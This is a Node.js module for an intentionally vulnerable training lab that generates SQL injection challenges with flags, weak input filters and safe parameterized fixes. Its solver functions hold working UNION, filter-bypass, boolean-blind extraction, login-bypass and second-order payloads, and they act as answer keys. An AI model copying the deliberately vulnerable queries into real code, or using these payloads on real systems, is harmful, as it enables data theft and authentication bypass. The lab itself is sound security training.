// ============================================================
// OKAMI lab instances: 415 individually exploitable challenges
// ============================================================
// Every catalog entry is a real, separate target at /api/v1/labs/<ID>. Each has its own flag, its own context
// (where the input lands) and its own filter (what the developer "tried"), so the working request differs.
// Each instance is gated on an existing FIX_CATALOG id: applying that fix makes it stop leaking the flag.
// INTENTIONALLY VULNERABLE: training use only.
//
// Flags are HMAC(LAB_FLAG_KEY, id). Anyone with code execution on this container can read LAB_FLAG_KEY, so a
// flag alone is not proof of a finding: analysts also ask for the reproduction request.
// ============================================================
const crypto = require('crypto');

// deploy/up.sh sets LAB_FLAG_KEY. Without it the key is random per process, so flags are never predictable.
const KEY = process.env.LAB_FLAG_KEY || crypto.randomBytes(24).toString('hex');
const flagOf = (id) => 'FLAG{' + id + '-' + crypto.createHmac('sha256', KEY).update(id).digest('hex').slice(0, 8) + '}';

const defs = []; // every instance, in catalog order
const byId = new Map();

// add({ id, sub, fix, title, auth, handle(req, res, d), solve(call, d) , variant })
function add(d) {
  d.flag = flagOf(d.id);
  defs.push(d);
  byId.set(d.id, d);
}

// ---------------------------------------------------------------- helpers shared by the classes
function cookies(req) {
  const out = {};
  String(req.headers.cookie || '').split(';').forEach((p) => {
    const i = p.indexOf('=');
    if (i > 0) out[p.slice(0, i).trim()] = decodeURIComponent(p.slice(i + 1).trim());
  });
  return out;
}
const rejected = (res, why) => res.status(400).json({ success: false, error: { code: 'REJECTED', message: why || 'Input rejected' } });

// ---------------------------------------------------------------- SQL injection (50 + 20)
const { DatabaseSync } = require('node:sqlite');
const sql = new DatabaseSync(':memory:');
sql.exec(`CREATE TABLE items (id INTEGER, name TEXT, note TEXT, e1 TEXT, e2 TEXT);
  INSERT INTO items VALUES (1,'widget','A plain widget','a','b'),(2,'gadget','A shiny gadget','c','d'),(3,'doohickey','Out of stock','e','f');`);
const ALLCOLS = ['id', 'name', 'note', 'e1', 'e2'];

function vault(idx, flag) {
  sql.exec(`CREATE TABLE v${idx} (secret TEXT); INSERT INTO v${idx} VALUES ('${flag}');`);
}

// Where the value lands in the query. vuln() concatenates, safe() binds (the real fix).
const CTX = {
  str:    { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  num:    { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id=${q}`,                              safe: (q, c) => [`SELECT ${c} FROM items WHERE id=?`, [parseInt(q, 10) || 0]] },
  like:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name LIKE '%${q}%'`,                   safe: (q, c) => [`SELECT ${c} FROM items WHERE name LIKE ?`, ['%' + q + '%']] },
  glob:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE name GLOB '${q}*'`,                       safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  inlist: { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id IN (${q})`,                         safe: (q, c) => [`SELECT ${c} FROM items WHERE id=?`, [parseInt(q, 10) || 0]] },
  paren:  { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE (name='${q}')`,                        safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  subq:   { in: 'q',      vuln: (q, c) => `SELECT ${c} FROM items WHERE id IN (SELECT id FROM items WHERE name='${q}')`, safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  json:   { in: 'body',   vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  header: { in: 'header', vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
  cookie: { in: 'cookie', vuln: (q, c) => `SELECT ${c} FROM items WHERE name='${q}'`,                          safe: (q, c) => [`SELECT ${c} FROM items WHERE name=?`, [q]] },
};
// What the developer filtered. Each returns null to accept (possibly rewriting the input) or an error string.
const FILTER = {
  none:    { desc: 'no filter',                          run: (q) => q },
  nospace: { desc: 'spaces are stripped',                run: (q) => q.replace(/\s/g, '') },
  kwcase:  { desc: 'lower-case SQL keywords are blocked', run: (q) => (/(union|select|from|where)/.test(q) ? null : q) },
  nocmt:   { desc: 'SQL comment markers are stripped',    run: (q) => q.replace(/--|#|\/\*|\*\//g, '') },
  short:   { desc: 'input is limited to 64 characters',   run: (q) => (q.length > 64 ? null : q) },
};

// The input value a request carries for a context.
function sqlInput(req, ctx) {
  if (ctx.in === 'body') return String((req.body || {}).name || '');
  if (ctx.in === 'header') return String(req.headers['x-tenant'] || '');
  if (ctx.in === 'cookie') return String(cookies(req).lab_q || '');
  return String(req.query.q || '');
}
function runSql(res, d, text, args, cols) {
  try {
    const rows = sql.prepare(text).all(...(args || []));
    return res.json({ success: true, data: { results: rows.map((r) => Object.values(r)), count: rows.length } });
  } catch (e) {
    return res.status(500).json({ success: false, error: { code: 'SQL_ERROR', message: e.message, query: d.fixed ? undefined : text } });
  }
}
// Builds the request that makes `inner` (a payload that must complete the query) land in a context.
function sqlReq(d, payload) {
  const ctx = CTX[d.variant.ctx];
  if (ctx.in === 'body') return ['POST', `/api/v1/labs/${d.id}`, { body: { name: payload } }];
  if (ctx.in === 'header') return ['GET', `/api/v1/labs/${d.id}`, { headers: { 'X-Tenant': payload } }];
  if (ctx.in === 'cookie') return ['GET', `/api/v1/labs/${d.id}`, { headers: { Cookie: 'lab_q=' + encodeURIComponent(payload) } }];
  return ['GET', `/api/v1/labs/${d.id}?q=${encodeURIComponent(payload)}`, {}];
}
// The UNION payload for a context + filter (what the solver "types").
function unionPayload(d) {
  const { ctx, filter, ncols, idx } = d.variant;
  const nulls = ',1'.repeat(ncols - 1);
  let U = `UNION SELECT secret${nulls} FROM v${idx}`;
  let open = { str: "'", num: '0 ', like: "x%'", glob: "x'", inlist: '0) ', paren: "') ", subq: "x') ", json: "'", header: "'", cookie: "'" }[ctx];
  if (filter === 'kwcase') U = `UnIoN SeLeCt secret${nulls} FrOm v${idx}`;
  // Ending: comment out the rest, or (when comments are stripped) rebalance the original tail.
  let tail = ctx === 'num' || ctx === 'inlist' ? '' : ' -- ';
  if (ctx === 'inlist') tail = ' -- ';
  if (filter === 'nocmt') {
    tail = { str: " WHERE ''='", num: '', like: " WHERE '1' LIKE '1", glob: " WHERE '1' GLOB '1", inlist: ' WHERE (1', paren: " WHERE ('1'='1", subq: " WHERE ('1'='1", json: " WHERE ''='", header: " WHERE ''='", cookie: " WHERE ''='" }[ctx];
    if (filter === 'nocmt' && ctx === 'num') tail = '';
  }
  let p = open + U + tail;
  if (filter === 'nospace') p = p.replace(/ /g, '/**/');
  if (filter === 'short') p = open + U + tail.trim();
  return p;
}
function findFlag(res) {
  const m = JSON.stringify(res.json || res.text || '').match(/FLAG\{[^}]+\}/);
  return m ? m[0] : null;
}

(function sqlInjection() {
  const ctxs = Object.keys(CTX), filters = Object.keys(FILTER);
  let n = 0;
  for (const filter of filters) {
    for (const ctx of ctxs) {
      n++;
      const idx = defs.length;
      const id = 'INJ-SQL-' + String(n).padStart(3, '0');
      const ncols = 2 + (n % 4);
      const d = {
        id, sub: 'SQL Injection', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: n <= 10 ? 'P1 Critical' : 'P2 High', owasp: 'A03:2021',
        technique: `UNION-based injection in a ${ctx} context; ${FILTER[filter].desc}`,
        title: `Product lookup (${ctx} context)`,
        variant: { ctx, filter, ncols, idx },
        hint: `A product lookup that takes its input from the ${CTX[ctx].in === 'q' ? 'q query parameter' : CTX[ctx].in}.`,
        handle(req, res) {
          let q = sqlInput(req, CTX[ctx]);
          const cols = ALLCOLS.slice(0, ncols).join(',');
          if (this.fixedNow) { const [t, a] = CTX[ctx].safe(q, cols); return runSql(res, this, t, a); }
          q = FILTER[filter].run(q);
          if (q === null) return rejected(res, 'Blocked by input filter');
          return runSql(res, this, CTX[ctx].vuln(q, cols), [], cols);
        },
        async solve(call) {
          const [m, p, o] = sqlReq(this, unionPayload(this));
          return findFlag(await call(m, p, o));
        },
      };
      vault(idx, flagOf(id));
      add(d);
    }
  }
})();

// ---- SQL Injection Extended (20): blind boolean x10, login bypass x5, second-order x5
(function sqlExtended() {
  let n = 0;
  const blindCtx = ['str', 'num', 'like', 'glob', 'paren'];
  const blindFilters = ['none', 'kwcase'];
  const oracle = (d, cond) => {
    // `cond` is a boolean SQL expression; wrap it so the whole thing is true/false in the context.
    const { ctx, filter } = d.variant;
    const kw = filter === 'kwcase' ? (s) => s.replace(/SELECT/g, 'SeLeCt').replace(/FROM/g, 'FrOm').replace(/WHERE/g, 'WhErE') : (s) => s;
    const c = kw(cond);
    return { str: `x' OR (${c}) -- `, num: `0 OR (${c})`, like: `x%' OR (${c}) -- `, glob: `x' OR (${c}) -- `, paren: `x') OR (${c}) -- ` }[ctx];
  };
  for (const filter of blindFilters) {
    for (const ctx of blindCtx) {
      n++;
      const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
      vault(idx, flagOf(id));
      add({
        id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P1 Critical', owasp: 'A03:2021',
        technique: `Boolean-blind injection in a ${ctx} context (the page only says found / not found); ${FILTER[filter].desc}`,
        title: `Stock check (${ctx} context, blind)`, variant: { ctx, filter, idx },
        hint: 'A stock check that answers only found: true or false.',
        handle(req, res) {
          let q = String(req.query.q || '');
          const tpl = { str: (x) => `SELECT 1 FROM items WHERE name='${x}'`, num: (x) => `SELECT 1 FROM items WHERE id=${x}`, like: (x) => `SELECT 1 FROM items WHERE name LIKE '%${x}%'`, glob: (x) => `SELECT 1 FROM items WHERE name GLOB '${x}*'`, paren: (x) => `SELECT 1 FROM items WHERE (name='${x}')` }[ctx];
          if (this.fixedNow) q = q.replace(/[^A-Za-z0-9 ]/g, '');
          else { q = FILTER[filter].run(q); if (q === null) return rejected(res, 'Blocked by input filter'); }
          try { return res.json({ success: true, data: { found: sql.prepare(tpl(q)).all().length > 0 } }); }
          catch (e) { return res.json({ success: true, data: { found: false } }); }
        },
        async solve(call) {
          const ask = async (cond) => (await call('GET', `/api/v1/labs/${this.id}?q=${encodeURIComponent(oracle(this, cond))}`)).json?.data?.found === true;
          let out = '';
          for (let pos = 1; pos <= 40; pos++) {
            let lo = 32, hi = 126;
            while (lo < hi) {
              const mid = (lo + hi) >> 1;
              if (await ask(`SELECT unicode(substr(secret,${pos},1)) > ${mid} FROM v${idx}`)) lo = mid + 1; else hi = mid;
            }
            out += String.fromCharCode(lo);
            if (out.endsWith('}')) break;
          }
          return /^FLAG\{/.test(out) ? out : null;
        },
      });
    }
  }
  // login bypass: the flag is the "admin session" reward
  const loginCtx = ['user-str', 'pass-str', 'user-paren', 'user-like', 'user-num'];
  loginCtx.forEach((lc) => {
    n++;
    const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
    sql.exec(`CREATE TABLE u${idx} (user TEXT, pass TEXT, uid INTEGER); INSERT INTO u${idx} VALUES ('admin','${crypto.randomBytes(9).toString('hex')}',1);`);
    const q = {
      'user-str':   (u, p) => `SELECT * FROM u${idx} WHERE user='${u}' AND pass='${p}'`,
      'pass-str':   (u, p) => `SELECT * FROM u${idx} WHERE pass='${p}' AND user='${u}'`,
      'user-paren': (u, p) => `SELECT * FROM u${idx} WHERE (user='${u}') AND (pass='${p}')`,
      'user-like':  (u, p) => `SELECT * FROM u${idx} WHERE user LIKE '${u}' AND pass='${p}'`,
      'user-num':   (u, p) => `SELECT * FROM u${idx} WHERE uid=${u} AND pass='${p}'`,
    }[lc];
    add({
      id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P1 Critical', owasp: 'A03:2021',
      technique: `Authentication bypass through SQL injection (${lc})`, title: `Staff portal login (${lc})`, variant: { lc, idx },
      hint: 'POST {user, pass} to log in to a staff portal. You do not know the password.',
      handle(req, res) {
        const b = req.body || {}; const u = String(b.user == null ? '' : b.user), p = String(b.pass == null ? '' : b.pass);
        try {
          const rows = this.fixedNow
            ? sql.prepare(`SELECT * FROM u${idx} WHERE user=? AND pass=?`).all(u, p)
            : sql.prepare(q(u, p)).all();
          return rows.length ? res.json({ success: true, data: { loggedInAs: rows[0].user, flag: this.flag } }) : res.status(401).json({ success: false, error: { code: 'AUTH_FAILED', message: 'Wrong user or password' } });
        } catch (e) { return res.status(500).json({ success: false, error: { code: 'SQL_ERROR', message: e.message } }); }
      },
      async solve(call) {
        const body = { 'user-str': { user: "admin' -- ", pass: 'x' }, 'pass-str': { user: 'admin', pass: "x' OR '1'='1" }, 'user-paren': { user: "admin') -- ", pass: 'x' }, 'user-like': { user: "admin' -- ", pass: 'x' }, 'user-num': { user: '1 -- ', pass: 'x' } }[lc];
        return findFlag(await call('POST', `/api/v1/labs/${this.id}`, { body }));
      },
    });
  });
  // second-order: the stored value is trusted when it is used later
  [2, 3, 4, 5, 2].forEach((ncols, k) => {
    n++;
    const idx = defs.length, id = 'SQL-Ext-' + String(n).padStart(3, '0');
    vault(idx, flagOf(id));
    const store = new Map();
    const cols = ALLCOLS.slice(0, ncols).join(',');
    const second = ['str', 'num', 'like', 'str', 'paren'][k];
    add({
      id, sub: 'SQL Injection Extended', fix: 'sqli', auth: true, cwe: 'CWE-89', sev: 'P2 High', owasp: 'A03:2021',
      technique: `Second-order injection: a stored nickname is concatenated into a later query (${second})`, title: `Saved searches (second-order, ${second})`, variant: { second, ncols, idx },
      hint: 'POST /nickname {name} stores a nickname (safely). GET the same URL to see items for your nickname.',
      handle(req, res) {
        const who = req.user ? req.user.id : 'anon';
        if (req.method === 'POST') { store.set(who, String((req.body || {}).name || '')); return res.json({ success: true, data: { stored: true } }); }
        const nick = store.get(who) || '';
        if (this.fixedNow) return runSql(res, this, `SELECT ${cols} FROM items WHERE name=?`, [nick]);
        const text = { str: `SELECT ${cols} FROM items WHERE name='${nick}'`, num: `SELECT ${cols} FROM items WHERE id=${nick || 0}`, like: `SELECT ${cols} FROM items WHERE name LIKE '%${nick}%'`, paren: `SELECT ${cols} FROM items WHERE (name='${nick}')` }[second];
        return runSql(res, this, text, []);
      },
      async solve(call) {
        const nulls = ',1'.repeat(ncols - 1);
        const U = `UNION SELECT secret${nulls} FROM v${idx}`;
        const name = { str: `x' ${U} -- `, num: `0 ${U}`, like: `x%' ${U} -- `, paren: `x') ${U} -- ` }[second];
        await call('POST', `/api/v1/labs/${this.id}`, { body: { name } });
        return findFlag(await call('GET', `/api/v1/labs/${this.id}`));
      },
    });
  });
})();

// ---------------------------------------------------------------- install
// Later classes register themselves into `defs` above this line (see classes added below).

function install(app, deps) {
  const { authenticate, isFixed, FIX_FOR_CLASS } = deps;
  app.get('/api/v1/labs', authenticate, (req, res) => {
    res.json({ success: true, data: { total: defs.length, labs: defs.map((d) => ({ id: d.id, category: d.cat, subcategory: d.sub, title: d.title, severity: d.sev, hint: d.hint, route: '/api/v1/labs/' + d.id })) } });
  });
  const dispatch = (req, res, next) => {
    const d = byId.get(req.params.id);
    if (!d) return res.status(404).json({ success: false, error: { code: 'LAB_NOT_FOUND', message: 'No such lab' } });
    d.fixedNow = isFixed(d.fix);
    const run = () => { try { return d.handle.call(d, req, res); } catch (e) { return res.status(500).json({ success: false, error: { code: 'LAB_ERROR', message: e.message } }); } };
    return d.auth ? authenticate(req, res, run) : run();
  };
  app.all('/api/v1/labs/:id', dispatch);
  app.all('/api/v1/labs/:id/*splat', dispatch);
}

module.exports = { install, defs, byId, flagOf, add, cookies, rejected, findFlag, sql, vault };
